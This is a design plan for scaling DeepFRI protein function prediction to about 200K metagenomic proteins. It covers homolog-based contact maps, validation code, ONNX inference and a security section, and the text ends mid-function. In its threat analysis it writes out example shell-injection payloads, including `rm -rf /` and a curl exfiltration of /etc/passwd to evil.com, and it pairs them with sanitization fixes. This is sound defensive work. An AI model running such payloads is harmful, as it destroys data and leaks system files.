# Plan

## Scalability Plan for DeepFRI Protein Function Prediction at Metagenomics Scale — Security Focus

### Executive Summary

This plan transforms DeepFRI from a single-protein annotation tool into a metagenomics-scale pipeline capable of annotating 200K+ proteins from the UHGP catalog. The architecture follows the proven Metagenomic-DeepFRI (mDeepFRI) approach — hierarchical homolog search via MMseqs2, compressed structure databases via FoldComp, contact map alignment via PyOpal, and ONNX-based inference — while adding robust data integrity validation, input sanitization, provenance verification for model weights, and secure handling of intermediate artifacts in shared-compute environments. The plan is grounded in the actual DeepFRI codebase (TensorFlow GCN with LSTM-LM features, GradCAM saliency) and the mDeepFRI reference implementation (pipeline.py, mmseqs.py, alignment.py, predict.pyx).

This security-focused variant addresses six specific threat vectors: (1) silent propagation of corrupted contact maps from structural homologs, (2) truncated or malformed FoldComp structures, (3) unauthenticated ONNX model weights downloaded from external servers, (4) injection attacks via malformed FASTA headers passed to shell commands, (5) tampering with the pickled error-ID blocklist, and (6) unauthorized access to intermediate files in multi-tenant HPC environments.

---

## 1. Architecture for Handling Proteins Without Known 3D Structures

### 1.1 Problem Analysis

The original DeepFRI requires a protein 3D structure (PDB format) to construct a C-alpha contact map (NxN binary matrix, thresholded at 6–10 Å) for GCN input. Most metagenomic proteins lack experimental structures. Computing structures de novo via AlphaFold2 or ESMFold for 200K proteins is prohibitively expensive (~2-5 minutes per protein on GPU for AlphaFold2, totaling ~280-700 GPU-hours).

### 1.2 Tiered Strategy: Homolog-Based Structure Transfer

The core insight from the mDeepFRI implementation and the Maranga et al. 2023 paper is that **you do not need the query protein's own structure** — you need a **structural homolog's contact map**, which can be transferred via sequence alignment. This achieves 99% annotation coverage versus 12% for orthology-only methods.

**Tier 1: Experimental structures (PDB100)**
- Search query sequences against PDB100 using MMseqs2 (sensitivity=5.7, e-value≤1e-3)
- Filter hits: sequence identity ≥50%, query and target coverage ≥90%
- Keep top-5 hits per query by bitscore; PyOpal selects the best alignment
- Expected coverage: ~5% of UHGP proteins
- Rationale: Experimental structures are highest evidence; PDB100 is searched first in the hierarchy

**Tier 2: AlphaFold DB predicted structures (afdb_swissprot_v4)**
- Search remaining unaligned queries against AlphaFold SwissProt via FoldComp-compressed database
- Same MMseqs2 parameters as Tier 1
- Expected additional coverage: ~40-55% of UHGP proteins
- Rationale: AlphaFold predictions for SwissProt are high-confidence (median pLDDT >80)

**Tier 3: ESMFold Atlas / high-quality clustered structures (esmatlas_v2023_02, highquality_clust30)**
- Search remaining unaligned queries against ESM Atlas and clustered high-quality predictions
- Expected additional coverage: ~20-35% of UHGP proteins
- Rationale: ESMFold covers more taxonomic diversity than AlphaFold for microbial proteins

**Tier 4: CNN fallback (sequence-only)**
- Proteins without structural homologs above 50% identity / 90% coverage are annotated using DeepFRI's CNN branch
- CNN takes only the one-hot encoded sequence (Nx26 matrix) — no contact map required
- Expected coverage for remaining: ~5-15% of proteins

### 1.3 Shrinking Query Mechanism

Adopt the mDeepFRI "shrinking query" optimization (pipeline.py lines 258-265): after searching each database, sequences that found hits are removed from the query set for subsequent databases. PDB100 is exempted because its structures have a ~10% contact map failure rate due to PDB formatting inconsistencies. For 200K proteins, if PDB covers 5% and AlphaFold covers 55%, the ESM Atlas search operates on only ~40% of the dataset.

### 1.4 Contact Map Alignment from Homolog to Query

For each query with a structural homolog:
1. Extract C-alpha coordinates from the homolog structure (via biotite for PDB/mmCIF, via FoldComp decompression for predicted structures)
2. Compute contact map from C-alpha coordinates at 6 Å threshold (squared Euclidean distance, Cython-optimized via `pairwise_sqeuclidean` in contact_map_utils.pyx)
3. Sparsify contact map via `np.argwhere(cmap == 1)`
4. Align contact map from target to query using gapped alignment strings from PyOpal (Cython-optimized `align_contact_map` with `generated_contacts=2` for gap-fill heuristic)
5. Result: query-length NxN binary contact map suitable for GCN input

### 1.5 Contact Map Data Integrity Validation

**Problem:** Contact maps transferred from structural homologs may be silently corrupted through PDB formatting failures (~10% rate), FoldComp decompression errors, or coordinate extraction bugs. A corrupted contact map passed to the GCN will produce confidently wrong predictions without any error signal.

**Multi-layer validation guards:**

**Layer 1 — Coordinate extraction validation (before contact map computation):**
```python
class ValidatedCAlphaCoordinates(CAlphaCoordinates):
    def __init__(self, structure_id: str, coords: np.ndarray):
        super().__init__(structure_id, coords)
        # Validate coordinate array is not truncated
        if coords.shape[0] < 10:
            raise ContactMapIntegrityError(
                f"Structure {structure_id}: only {coords.shape[0]} C-alpha atoms "
                f"extracted — likely truncated or corrupted")
        # Validate no NaN/Inf values in coordinates
        if not np.all(np.isfinite(coords)):
            raise ContactMapIntegrityError(
                f"Structure {structure_id}: non-finite coordinate values detected")
        # Validate physically plausible coordinate range (PDB units: Angstroms)
        coord_range = np.ptp(coords, axis=0)
        if np.any(coord_range > 2000) or np.all(coord_range < 1.0):
            raise ContactMapIntegrityError(
                f"Structure {structure_id}: coordinate range {coord_range} "
                f"outside plausible bounds for a protein structure")
```

**Layer 2 — Contact map geometric validation (after computation):**
```python
def validate_contact_map(cmap: np.ndarray, seq_length: int, structure_id: str):
    """Validate contact map before passing to GCN."""
    # Dimension check: must match query sequence length
    if cmap.shape[0] != seq_length or cmap.shape[1] != seq_length:
        raise ContactMapIntegrityError(
            f"{structure_id}: contact map shape {cmap.shape} != "
            f"expected ({seq_length}, {seq_length})")
    # Symmetry check
    if not np.allclose(cmap, cmap.T):
        raise ContactMapIntegrityError(
            f"{structure_id}: contact map is not symmetric")
    # Binary values check
    if not np.all(np.isin(cmap, [0, 1])):
        raise ContactMapIntegrityError(
            f"{structure_id}: contact map contains non-binary values")
    # Diagonal must be all 1s (self-contact)
    if not np.all(np.diag(cmap) == 1):
        raise ContactMapIntegrityError(
            f"{structure_id}: contact map diagonal is not all 1s")
    # Contact density sanity check
    contact_density = np.sum(cmap) / (seq_length * seq_length)
    if contact_density < 0.001 or contact_density > 0.5:
        raise ContactMapIntegrityError(
            f"{structure_id}: contact density {contact_density:.4f} "
            f"outside plausible range [0.001, 0.5]")
```

**Layer 3 — Alignment-level validation (after contact map transfer):**
- Verify that the aligned contact map has at least `min(10, 0.01 * seq_length)` non-diagonal contacts
- If the aligned contact map has fewer contacts than expected given the alignment identity, log a warning and flag the protein for manual review
- Track per-database contact map failure rates; if a database exceeds 20% failure rate (vs the expected ~10% for PDB), halt and alert the user

**Layer 4 — PDB formatting failure handling (existing ~10% rate):**
- Catch `IndexError` during `align_contact_map` as currently implemented (bio_utils.py lines 374-379)
- **Enhancement:** Also catch `ValueError` from coordinate validation and `ContactMapIntegrityError`
- Log the failure with structure ID, database name, and failure reason
- Fall through to predicted structure databases or CNN
- Track cumulative failure rate per database and abort if it exceeds a configurable threshold (default: 25%)
- Write a `contact_map_failures.tsv` audit log with columns: `query_id, target_id, db_name, failure_type, failure_message, timestamp`

### 1.6 Handling Known Hard Problems

Based on mDeepFRI's documented failure modes:

- **PDB formatting inconsistencies (~10% failure rate)**: Validated via Layer 4 above
- **FoldComp header inconsistencies**: ESM databases require `sed` header correction; database names must NOT be renamed (mmseqs.py lines 772-776)
- **Broken structures in highquality_clust30**: Pre-filter using validated error ID list (see Section 8.4 for tamper protection)
- **Non-standard amino acids**: Use 193-entry substitution table from OpenMM/pdbfixer (bio_utils.py lines 48-193)
- **Selenoproteins**: Remove sequences containing selenocysteine (U) before alignment
- **UniProt header parsing**: Detect pipe-delimited format, use accession as sequence ID (with sanitization — see Section 8.2)
- **Gzip vs bgzip**: pysam's FastaFile requires bgzip; silently re-encode standard gzip via `tabix_compress`

---

## 2. Strategies for Leveraging Protein Structures for Novel Microbial Targets

### 2.1 Hierarchical FoldComp Database Strategy

Instead of computing structures de novo, leverage existing predicted structure databases compressed with FoldComp (~20x compression):

| Database | Coverage | Quality | Size (compressed) |
|----------|----------|---------|-------------------|
| PDB100 (ColabFold) | Experimental structures, ~200K chains | Gold standard | ~2 GB |
| afdb_swissprot_v4 | AlphaFold SwissProt, ~540K structures | High (pLDDT>80 median) | ~3 GB |
| highquality_clust30 | Clustered high-quality subset | High | ~8 GB |
| esmatlas_v2023_02 | ESMFold Atlas, ~770M structures | Variable | ~100+ GB |

**Recommended database order for UHGP gut microbiome proteins:**
1. PDB100 (always first — highest evidence)
2. afdb_swissprot_v4 (well-curated, high confidence)
3. highquality_clust30 (good coverage of microbial diversity, pre-filtered for quality)

### 2.2 FoldComp Structure Validation Guards

**Problem:** Corrupted or truncated FoldComp structures can propagate silently through the pipeline. FoldComp databases may contain entries that decompress to incomplete PDB records (known issue: FoldComp issue #56 for highquality_clust30), or the decompression itself may fail silently, producing zero-length or partial output.

**Validation at decompression time:**

```python
def safe_foldcomp_decompress(db_path: str, entry_id: str) -> str:
    """Decompress a FoldComp entry with validation."""
    import foldcomp

    try:
        with foldcomp.open(db_path) as db:
            pdb_string = db[entry_id]
    except (KeyError, RuntimeError, IndexError) as e:
        raise FoldCompDecompressionError(
            f"FoldComp decompression failed for {entry_id} in {db_path}: {e}")

    # Validate decompressed output is not empty or truncated
    if not pdb_string or len(pdb_string) < 100:
        raise FoldCompDecompressionError(
            f"FoldComp entry {entry_id}: decompressed output is empty or truncated "
            f"({len(pdb_string) if pdb_string else 0} bytes)")

    # Validate PDB format: must contain ATOM records
    atom_lines = [l for l in pdb_string.split('\n') if l.startswith('ATOM')]
    if len(atom_lines) < 10:
        raise FoldCompDecompressionError(
            f"FoldComp entry {entry_id}: only {len(atom_lines)} ATOM records — "
            f"likely corrupted")

    # Validate C-alpha atoms exist
    ca_lines = [l for l in atom_lines if l[12:16].strip() == 'CA']
    if len(ca_lines) < 5:
        raise FoldCompDecompressionError(
            f"FoldComp entry {entry_id}: only {len(ca_lines)} C-alpha atoms — "
            f"likely malformed structure")

    return pdb_string
```

**Database-level integrity check (run once at database initialization):**
```python
def validate_foldcomp_database(db_path: str, sample_size: int = 100) -> dict:
    """Spot-check a FoldComp database for corruption."""
    import foldcomp
    import random

    results = {"total_checked": 0, "passed": 0, "failed": 0, "failures": []}

    with foldcomp.open(db_path) as db:
        entries = list(db.keys())
        sample = random.sample(entries, min(sample_size, len(entries)))

        for entry_id in sample:
            results["total_checked"] += 1
            try:
                safe_foldcomp_decompress(db_path, entry_id)
                results["passed"] += 1
            except FoldCompDecompressionError as e:
                results["failed"] += 1
                results["failures"].append(str(e))

    failure_rate = results["failed"] / results["total_checked"]
    if failure_rate > 0.05:
        logger.warning(
            f"FoldComp database {db_path}: {failure_rate:.1%} sample failure rate. "
            f"Database may be corrupted.")

    return results
```

### 2.3 Identity Threshold Justification

The 50% identity threshold is where DeepFRI's GCN branch provides meaningful improvement over CNN-only. Below this, alignment quality degrades and transferred contact maps may be misleading. The 90% coverage threshold ensures the structural homolog covers nearly the full protein.

### 2.4 Database Selection for Novel Microbial Targets

For gut microbiome proteins from UHGP, many targets will be from poorly characterized taxa:
1. Start with PDB100 for any proteins with close experimental homologs
2. AlphaFold SwissProt for proteins from well-studied organisms (Bacteroides, E. coli, etc.)
3. highquality_clust30 for truly novel proteins from uncultured organisms
4. CNN fallback for proteins with no detectable structural homologs

---

## 3. Inference Optimization for Processing 200K+ Proteins

### 3.1 TensorFlow to ONNX Conversion

The original DeepFRI uses TensorFlow for both training and inference. The mDeepFRI approach converts models to ONNX format:

1. Export trained TensorFlow models (GCN and CNN, for each of MF/BP/CC/EC) to SavedModel format
2. Convert via `tf2onnx`: `python -m tf2onnx.convert --saved-model ./model --output model.onnx --opset 13`
3. Inference via `onnxruntime` (CPU) or `onnxruntime-gpu` (CUDA)
4. Automatic CUDA detection: provider order `["CUDAExecutionProvider", "CPUExecutionProvider"]`

**Measured speedup: 2-12x** over TensorFlow inference.

### 3.2 Batch Processing Optimizations

**Sort by sequence length before prediction** (pipeline.py lines 528-532):
- Both aligned (GCN) and unaligned (CNN) protein sets are sorted by sequence length
- This ensures proteins of similar size are processed consecutively, improving ONNX inference efficiency

**Per-protein inference with model reuse:**
- The mDeepFRI Predictor (predict.pyx) processes proteins one at a time via `forward_pass()` but reuses the loaded ONNX session
- Models are loaded per-mode (MF, BP, CC) and deleted after use
- Thread control: both `intra_op_num_threads` and `inter_op_num_threads` set to user-specified thread count

**Chunk-based processing for memory management:**
- For 200K proteins, process in chunks of 10,000-50,000
- Write intermediate results to disk between chunks
- Use `--skip-matrix` flag to avoid writing full prediction matrices (can exceed 50MB per ontology mode)

### 3.3 Parallelism Strategy

| Component | Parallelism | Implementation |
|-----------|-------------|----------------|
| MMseqs2 search | `--threads` parameter | Built-in MMseqs2 parallelism |
| PyOpal alignment | `multiprocessing.Pool` | alignment.py line 314 |
| Contact map alignment | `multiprocessing.Pool` | pipeline.py line 479 |
| Cython pairwise distance | `prange` (OpenMP) | contact_map_utils.pyx |
| PDB structure fetching | `multiprocessing.Pool` | pdb.py line 144 |
| ONNX inference | `intra_op_num_threads` | predict.pyx lines 63-65 |

### 3.4 GPU Memory Management

- Single DeepFRI ONNX instance requires ~2 GB VRAM
- CUDA provider options: `{"cudnn_conv_algo_search": "DEFAULT"}` (predict.pyx lines 67-70)
- For workstations with >8 GB VRAM, multiple ONNX sessions could run in parallel, but current implementation processes modes sequentially and frees memory between modes

### 3.5 Performance Targets

| Configuration | Hardware | 200K proteins | Per-protein |
|---------------|----------|---------------|-------------|
| **Minimal** | Laptop, 4 cores, no GPU, 16 GB RAM | ~24-48 hours | ~0.4-0.9 sec |
| **Standard** | Workstation, 16 cores, no GPU, 64 GB RAM | ~6-12 hours | ~0.1-0.2 sec |
| **Full** | HPC node, 32 cores, 1 GPU (A100), 128 GB RAM | ~2-4 hours | ~0.04-0.07 sec |

---

## 4. CLI and Packaging Design for Biologist End-Users

### 4.1 Installation

Target: `pip install mdeepfri && mdeepfri predict-function -i proteins.fasta -o results/`

**Package structure:**
```
mdeepfri/
├── __init__.py
├── cli.py              # Click-based CLI (main entry point)
├── pipeline.py          # Orchestration logic
├── alignment.py         # PyOpal alignment
├── bio_utils.py         # Structure loading, coordinate extraction
├── contact_map.py       # Contact map classes
├── contact_map_utils.pyx # Cython-optimized contact map operations
├── database.py          # FoldComp database management
├── mmseqs.py            # MMseqs2 bindings
├── predict.pyx          # Cython ONNX predictor
├── pdb.py               # PDB100 handling
├── go_propagation.py    # GO-term true-path propagation
├── utils.py             # Shell commands, FASTA I/O
├── security.py          # Input validation, provenance checks
└── assets/
    ├── highquality_clust30_error_ids.json   # JSON (not pickle) blocklist
    └── model_checksums.json                  # SHA-256 hashes for ONNX models
```

**Dependencies:**
- Python >=3.11, <3.13
- Click ~=8.0 (CLI framework)
- numpy ~=2.3, biotite >=1.3, pysam >=0.18
- pyopal ~=0.7 (SIMD-accelerated alignment)
- foldcomp (latest) (structure database access)
- onnxruntime (CPU) or onnxruntime-gpu (GPU, Linux x86_64 only)
- obonet >=0.3, networkx >=2.6 (GO ontology)
- tqdm (progress bars)
- Build: setuptools >=80, cython ~=3.0, archspec ~=0.2.0

**External binaries (auto-installed):**
- MMseqs2: bundled at `{package_root}/../mmseqs/bin/mmseqs`
- FoldComp: binary at `{package_root}/../foldcomp_bin`

### 4.2 CLI Design (Click-based)

```bash
# Complete workflow: one command
mdeepfri predict-function \
  -i proteins.fasta \
  -o results/ \
  -w /path/to/weights \
  -d /path/to/afdb_swissprot_v4 \
  -d /path/to/highquality_clust30 \
  -p mf -p bp -p cc \
  -t 8 \
  --skip-matrix

# Download models with provenance verification
mdeepfri get-models -o weights/ -v 1.1 --verify-checksums

# Validate database integrity
mdeepfri validate-database -d /path/to/afdb_swissprot_v4 --sample-size 200
```

**Key CLI parameters and defaults:**
| Parameter | Default | Range | Purpose |
|-----------|---------|-------|---------|
| `-s` / `--mmseqs-sensitivity` | 5.7 | 1.0-7.5 | MMseqs2 search sensitivity |
| `--mmseqs-min-identity` | 0.5 | 0.0-1.0 | Minimum sequence identity |
| `--mmseqs-min-coverage` | 0.9 | 0.0-1.0 | Minimum query/target coverage |
| `--mmseqs-max-evalue` | 0.001 | >0 | Maximum e-value |
| `--top-k` | 5 | ≥1 | Top hits to retain per query |
| `-t` / `--threads` | 1 | ≥1 | Thread count |
| `--skip-pdb` | False | flag | Skip PDB100 search |
| `--skip-matrix` | False | flag | Save disk space |
| `--verify-checksums` | True | flag | Verify ONNX model checksums |
| `--secure-tmpdir` | False | flag | Restrict temp directory permissions |
| `--audit-log` | None | path | Write security audit log |

### 4.3 Quick-Start for Biologists

```bash
# Install
pip install mdeepfri

# Download model weights (with automatic checksum verification)
mdeepfri get-models -o ~/mdeepfri_weights/ -v 1.1

# Annotate proteins
mdeepfri predict-function \
  -i my_proteins.fasta \
  -o my_results/ \
  -w ~/mdeepfri_weights/ \
  -p mf -p bp -p cc \
  -t 4
```

---

## 5. Interpretability: Making GCN Predictions Biologically Meaningful

### 5.1 GradCAM Saliency Maps

DeepFRI includes a built-in interpretability mechanism: **Gradient-weighted Class Activation Mapping (GradCAM)**, adapted for GCNs.

**How it works** (Predictor.py `GradCAM` class):
1. Build a gradient model from model inputs to the GCNN_concatenate layer output and the final prediction
2. For each predicted GO term, compute gradients of the GO term prediction with respect to the concatenated GCN feature map
3. Weight the feature map channels by their mean gradients
4. Sum the weighted feature maps to produce a per-residue activation score
5. Normalize to [0, 1] range

### 5.2 Implementation for Scale

**Two-tier interpretability:**

**Tier 1 — Lightweight (always computed):**
- Prediction score per GO term (threshold ≥0.1 for inclusion, ≥0.5 for significant)
- Network type used (GCN vs CNN)
- Alignment metadata: target ID, database name, sequence identity, coverage
- Information content (IC) of predicted GO terms
- **Contact map integrity flag:** whether the contact map passed all validation layers

**Tier 2 — Deep interpretability (on-demand):**
- GradCAM saliency maps for high-scoring predictions (score ≥0.5) or user-selected proteins
- Output: JSON file with per-residue saliency vectors per GO term
- **Note:** Requires TensorFlow model (not ONNX), so saliency is a post-hoc analysis step

### 5.3 Verification Features for Biologists

**a) Cross-reference with known annotations:**
- Compare DeepFRI predictions against eggNOG-mapper annotations when available
- Report concordance rate (~70% at score≥0.2, ~73% at score≥0.5 per Maranga et al.)

**b) Confidence stratification:**
- Score ≥0.5: "High confidence"
- Score 0.2-0.5: "Standard quality"
- Score 0.1-0.2: "Low confidence"

**c) Structural evidence reporting:**
- For GCN predictions, report the structural template used, sequence identity, and database source
- Report whether the contact map passed integrity validation
- Flag any predictions derived from PDB structures in the known ~10% failure category

**d) GO term propagation:**
- True-path rule via `obonet` and `networkx`

**e) Information Content (IC) reporting:**
- IC per predicted GO term based on UniProt frequency

### 5.4 Visualization Output

- Per-residue saliency as PyMOL script
- Per-residue saliency as heatmap image
- Window-averaged saliency (default window=3)

---

## 6. Integration with Existing Bioinformatics Annotation Workflows

### 6.1 Output Format Compatibility

**Primary output: `results.tsv`** (TSV, tab-delimited)
```
protein	network_type	prediction_mode	go_term	score	go_name	aligned	target_id	db_name	query_identity	query_coverage	target_coverage	cmap_validated
```

The `cmap_validated` column is a boolean indicating whether the contact map passed all integrity checks.

**Secondary outputs:**
- `alignment_summary.tsv`: Per-protein alignment metadata
- `prediction_matrix_{mode}.tsv`: Full score matrix (optional)
- `results_propagated.tsv`: GO-propagated results (optional)
- `contact_map_failures.tsv`: Audit log of failed contact map validations
- `security_audit.log`: Security events (input sanitization, checksum verification, temp directory access)

### 6.2 WDL/Nextflow/Snakemake Integration

**Nextflow module:**
```nextflow
process deepfri_annotate {
    container 'quay.io/mdeepfri/mdeepfri:latest'
    input:
    path proteins_fasta
    path weights_dir
    path db_swissprot

    output:
    path "results/results.tsv", emit: annotations
    path "results/contact_map_failures.tsv", emit: cmap_failures

    script:
    """
    mdeepfri predict-function \
      -i ${proteins_fasta} \
      -o results/ \
      -w ${weights_dir} \
      -d ${db_swissprot} \
      -p mf -p bp -p cc \
      -t ${task.cpus} \
      --skip-matrix \
      --secure-tmpdir
    """
}
```

### 6.3 Workflow Positioning

```
Raw reads → Quality control (Trimmomatic/fastp)
         → Assembly (MegaHIT/SPAdes)
         → Gene prediction (Prodigal/MetaGeneMark)
         → Clustering (CD-HIT at 95% identity)
         → Annotation:
             ├── eggNOG-mapper (orthology-based, 12% GO coverage)
             ├── mDeepFRI (structure-based, 99% GO coverage)  ← THIS TOOL
             └── InterProScan (domain-based)
         → Downstream analysis
```

### 6.4 Docker/Singularity Container

```dockerfile
FROM python:3.12-slim
RUN pip install mdeepfri
RUN mdeepfri get-models -o /models -v 1.1 --verify-checksums
# Container runs as non-root by default
RUN useradd -m mdeepfri
USER mdeepfri
ENTRYPOINT ["mdeepfri"]
```

### 6.5 Programmatic API

```python
from mDeepFRI.pipeline import load_query_file, hierarchical_database_search, predict_protein_function

query_file = load_query_file("proteins.fasta", min_length=30, max_length=5000)
dbs = hierarchical_database_search(
    query_file, output_path="./search_results",
    databases=["afdb_swissprot_v4"], threads=8)
predict_protein_function(
    query_file, databases=dbs, weights="./weights",
    output_path="./results", deepfri_processing_modes=["mf", "bp", "cc"],
    skip_matrix=True, threads=8)
```

---

## 7. Modularity: Supporting Future Extension to PPI Features

### 7.1 Current Architecture Boundaries

```
Input (FASTA) → Validate → Search (MMseqs2) → Align (PyOpal) → Contact Map → Validate → Predict (ONNX) → Output (TSV)
```

Each stage communicates via well-defined data structures:
- `QueryFile`: sequences dict
- `Database`: paths dataclass
- `MMseqsResult`: structured numpy array
- `AlignmentResult`: gapped sequences, identity, coverage, coordinates
- `ContactMap`: NxN binary matrix (with validation)
- Prediction vector: 1D float array per protein

### 7.2 Extension Points for PPI Features

**a) Graph construction layer:**
- For PPI, extend to multi-protein graphs: intra-protein edges = contact map, inter-protein edges = predicted interactions
- The `MultiGraphConv` layer already supports multiple adjacency matrices

**b) Database layer extension:**
- Add a PPI database search step (e.g., STRING, IntAct) parallel to structural database search

**c) Plugin architecture:**
```python
class FeatureProvider(ABC):
    def search(self, query_sequences: Dict[str, str]) -> Dict[str, Any]: ...
    def extract_features(self, search_results: Any) -> Dict[str, np.ndarray]: ...
    def validate_features(self, features: Dict[str, np.ndarray]) -> bool: ...
```

The `validate_features` method ensures any new feature provider must implement integrity checks, following the same pattern as contact map validation.

### 7.3 Model Architecture Considerations

Recommendation: Start with post-hoc PPI integration (re-ranking/filtering predictions using PPI context), plan for multi-graph GCN with separate branches in a future version.

---

## 8. Security: Data Integrity, Input Sanitization, and Provenance

This section addresses the six specific threat vectors identified in the security guidance.

### 8.1 Contact Map Data Integrity (Threat: Silent Corruption from ~10% PDB Failure Rate)

**Problem:** The known ~10% PDB formatting failure rate means that roughly 1 in 10 contact maps derived from PDB structures may be incorrect. Currently, `IndexError` during `align_contact_map` is caught and logged, but subtler corruption (e.g., partial coordinate extraction, wrong chain selection) may pass silently.

**Solution: Defense-in-depth validation (detailed in Section 1.5):**

1. **Pre-computation validation:** Validate C-alpha coordinates are finite, non-empty, and within physically plausible ranges before computing the contact map
2. **Post-computation validation:** Validate contact map symmetry, binary values, diagonal, dimensions, and contact density
3. **Post-alignment validation:** Verify aligned contact map has sufficient non-diagonal contacts relative to protein length
4. **Database-level monitoring:** Track per-database failure rates with automatic abort threshold
5. **Audit trail:** Write all validation failures to `contact_map_failures.tsv` for post-hoc analysis

**Implementation specifics:**
- All validation functions raise `ContactMapIntegrityError` (a custom exception subclass)
- The pipeline catches this exception at the same level as the existing `IndexError` handler
- Failed proteins fall through to the next database tier or CNN fallback
- The `results.tsv` output includes a `cmap_validated` boolean column

### 8.2 Input Sanitization for FASTA Sequences (Threat: Shell Injection via Malformed Headers)

**Problem:** User-supplied FASTA headers are interpolated into shell commands via `run_command()` (used for MMseqs2 and FoldComp invocations) and `os.system()` (used for `sed` header correction in `extract_fasta_foldcomp`, mmseqs.py line 774). Malformed headers containing shell metacharacters could execute arbitrary commands.

**Specific attack vectors identified in the codebase:**

1. **`os.system(fr"sed -i 's/...' {output_file}")` (mmseqs.py line 774):** The `output_file` path is derived from user-supplied database paths. A path containing `'; rm -rf /; '` would execute the injected command.

2. **`run_command(f"{FOLDCOMP_PATH} extract ... {foldcomp_db} {output_file}")` (mmseqs.py line 769):** Same vector via the database path argument.

3. **FASTA header content:** Headers like `>protein_1; curl http://evil.com/exfil?data=$(cat /etc/passwd)` would not directly inject via `f.write(f">{seq_id}\n{seq}\n")` (mmseqs.py line 710), but could propagate into downstream shell commands if sequence IDs are used in file paths or command arguments.

4. **Pipe-delimited UniProt IDs (alignment.py lines 284-287):** Headers like `sp|P12345|PROT_HUMAN` are correctly split, but a header like `sp|$(id)|EXPLOIT` could inject if the split result is used in a shell context.

**Solution: Comprehensive input sanitization module (`security.py`):**

```python
import re
import shlex
from pathlib import Path

# Allowed characters in FASTA sequence IDs
SAFE_SEQID_PATTERN = re.compile(r'^[A-Za-z0-9_.\-|:]+$')

# Maximum sequence ID length (prevents buffer-related issues)
MAX_SEQID_LENGTH = 512

# Maximum sequence length (prevents memory exhaustion)
MAX_SEQUENCE_LENGTH = 50000

# Valid amino acid alphabet (20 standard + B, J, O, U, X, Z + gap)
VALID_AA_PATTERN = re.compile(r'^[ACDEFGHIKLMNPQRSTVWYBJOUXZ\-]+$', re.IGNORECASE)


def sanitize_fasta_header(header: str) -> str:
    """
    Sanitize a FASTA header to prevent shell injection.

    Strips the '>' prefix, validates characters, and truncates
    to maximum allowed length.

    Args:
        header: Raw FASTA header string (with or without '>')

    Returns:
        Sanitized sequence ID safe for use in shell commands

    Raises:
        FASTAValidationError: If header contains disallowed characters
    """
    seq_id = header.lstrip('>')

    # Strip whitespace and everything after first space (description)
    seq_id = seq_id.split()[0]

    # Handle UniProt pipe-delimited headers safely
    if '|' in seq_id:
        parts = seq_id.split('|')
        if len(parts) >= 2:
            seq_id = parts[1]  # Use accession
        else:
            seq_id = parts[0]

    # Validate against allowed character set
    if not SAFE_SEQID_PATTERN.match(seq_id):
        raise FASTAValidationError(
            f"FASTA header contains disallowed characters: "
            f"'{seq_id[:50]}...' — only alphanumerics, "
            f"underscores, dots, hyphens, pipes, and colons are allowed")

    # Truncate to maximum length
    if len(seq_id) > MAX_SEQID_LENGTH:
        raise FASTAValidationError(
            f"FASTA header exceeds maximum length ({MAX_SEQID_LENGTH}): "
            f"'{seq_id[:50]}...' ({len(seq_id)} chars)")

    return seq_id


def sanitize_sequence(seq: str, seq_id: str) -> str:
    """Validate and sanitize a protein sequence."""
    seq = seq.upper().strip()

    if len(seq) == 0:
        raise FASTAValidationError(f"Empty sequence for {seq_id}")

    if len(seq) > MAX_SEQUENCE_LENGTH:
        raise FASTAValidationError(
            f"Sequence {seq_id} exceeds maximum length "
            f"({MAX_SEQUENCE_LENGTH}): {len(seq)} residues")

    if not VALID_AA_PATTERN.match(seq):
        invalid_chars = set(seq) - set('ACDEFGHIKLMNPQRSTVWYBJOUXZ-')
        raise FASTAValidationError(
            f"Sequence {seq_id} contains invalid characters: "
            f"{invalid_chars}")

    return seq


def safe_shell_path(path: str) -> str:
    """
    Escape a file path for safe use in shell commands.

    Uses shlex.quote() to prevent shell injection via file paths.
    """
    return shlex.quote(str(Path(path).resolve()))
```

**Remediation of specific vulnerable code points:**

1. **Replace `os.system()` with `subprocess.run()`:**
```python
# BEFORE (vulnerable):
os.system(fr"sed -i 's/^>\(ESMFOLD V0 PREDICTION FOR \)\(.*\)/>\2/' {output_file}")

# AFTER (safe):
import subprocess
subprocess.run(
    ["sed", "-i", r"s/^>\(ESMFOLD V0 PREDICTION FOR \)\(.*\)/>\2/",
     str(output_file)],
    check=True, capture_output=True, timeout=300)
```

2. **Replace `run_command()` with argument-list `subprocess.run()`:**
```python
# BEFORE (vulnerable — string interpolation into shell):
run_command(f"{FOLDCOMP_PATH} extract --fasta -t {threads} {foldcomp_db} {output_file}")

# AFTER (safe — argument list, no shell):
subprocess.run(
    [str(FOLDCOMP_PATH), "extract", "--fasta", "-t", str(threads),
     str(foldcomp_db), str(output_file)],
    check=True, capture_output=True, timeout=3600)
```

3. **Validate all FASTA input on load:**
```python
# In load_query_file():
def load_query_file(query_file, min_length=None, max_length=None):
    from mDeepFRI.security import sanitize_fasta_header, sanitize_sequence

    query_file = QueryFile(filepath=query_file)
    query_file.load_sequences()

    # Sanitize all headers and sequences
    sanitized = {}
    for seq_id, seq in query_file.sequences.items():
        try:
            clean_id = sanitize_fasta_header(seq_id)
            clean_seq = sanitize_sequence(seq, clean_id)
            sanitized[clean_id] = clean_seq
        except FASTAValidationError as e:
            logger.warning("Skipping invalid sequence: %s", e)

    query_file.sequences = sanitized
    # ... rest of loading logic
```

### 8.3 ONNX Model Weight Provenance Verification (Threat: Tampered Models from External Servers)

**Problem:** DeepFRI ONNX model weights are downloaded from external servers (e.g., Flatiron Institute, ColabFold). A man-in-the-middle attack, a compromised server, or a DNS hijack could serve modified model weights that produce systematically biased predictions. Since the models predict protein function, tampered models could misannotate dangerous proteins or suppress safety-relevant GO terms.

**Solution: SHA-256 checksum verification with pinned hashes:**

```python
# assets/model_checksums.json — shipped with the package
{
    "version": "1.1",
    "models": {
        "GCN_MF_model.onnx": {
            "sha256": "a1b2c3d4...pinned_hash...",
            "size_bytes": 52428800,
            "source_url": "https://users.flatironinstitute.org/~renfrew/DeepFRI/..."
        },
        "GCN_BP_model.onnx": { ... },
        "GCN_CC_model.onnx": { ... },
        "CNN_MF_model.onnx": { ... },
        "CNN_BP_model.onnx": { ... },
        "CNN_CC_model.onnx": { ... }
    },
    "manifest_sha256": "...hash_of_this_file_content_excluding_this_field..."
}
```

**Download and verification implementation:**

```python
import hashlib
import json
from pathlib import Path

CHECKSUM_FILE = Path(__file__).parent / "assets" / "model_checksums.json"


def verify_model_checksum(model_path: str, expected_sha256: str) -> bool:
    """Verify SHA-256 checksum of a downloaded model file."""
    sha256 = hashlib.sha256()
    with open(model_path, "rb") as f:
        for chunk in iter(lambda: f.read(8192), b""):
            sha256.update(chunk)

    actual = sha256.hexdigest()
